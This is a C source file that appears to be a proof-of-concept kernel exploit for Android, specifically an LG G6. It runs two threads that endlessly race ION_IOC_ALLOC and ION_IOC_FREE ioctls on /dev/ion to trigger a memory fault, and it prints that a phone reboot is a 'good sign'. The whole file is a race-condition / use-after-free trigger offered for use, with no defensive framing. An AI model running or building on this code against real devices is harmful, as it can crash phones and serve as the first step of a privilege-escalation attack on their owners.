#include <stdio.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <pthread.h>
#include <unistd.h>
#include <linux/ion.h> // Ensure your NDK includes this

int ion_fd;
struct ion_allocation_data alloc_data;
struct ion_handle_data handle_data;

// Thread 1: Constant Allocation
void* thread_alloc(void* arg) {
    while(1) {
        ioctl(ion_fd, ION_IOC_ALLOC, &alloc_data);
    }
}

// Thread 2: Constant Freeing
void* thread_free(void* arg) {
    while(1) {
        handle_data.handle = alloc_data.handle;
        ioctl(ion_fd, ION_IOC_FREE, &handle_data);
    }
}

int main() {
    ion_fd = open("/dev/ion", O_RDONLY);
    if (ion_fd < 0) {
        perror("[-] Failed to open /dev/ion");
        return 1;
    }

    // Configure allocation (Values depend on LG G6 heap IDs)
    alloc_data.len = 0x1000;
    alloc_data.align = 0x1000;
    alloc_data.heap_id_mask = (1 << 0); // Usually system heap
    alloc_data.flags = 0;

    pthread_t t1, t2;
    pthread_create(&t1, NULL, thread_alloc, NULL);
    pthread_create(&t2, NULL, thread_free, NULL);

    printf("[+] Racing... if the phone reboots, you hit a memory fault (Good sign).\n");
    
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);

    return 0;
}
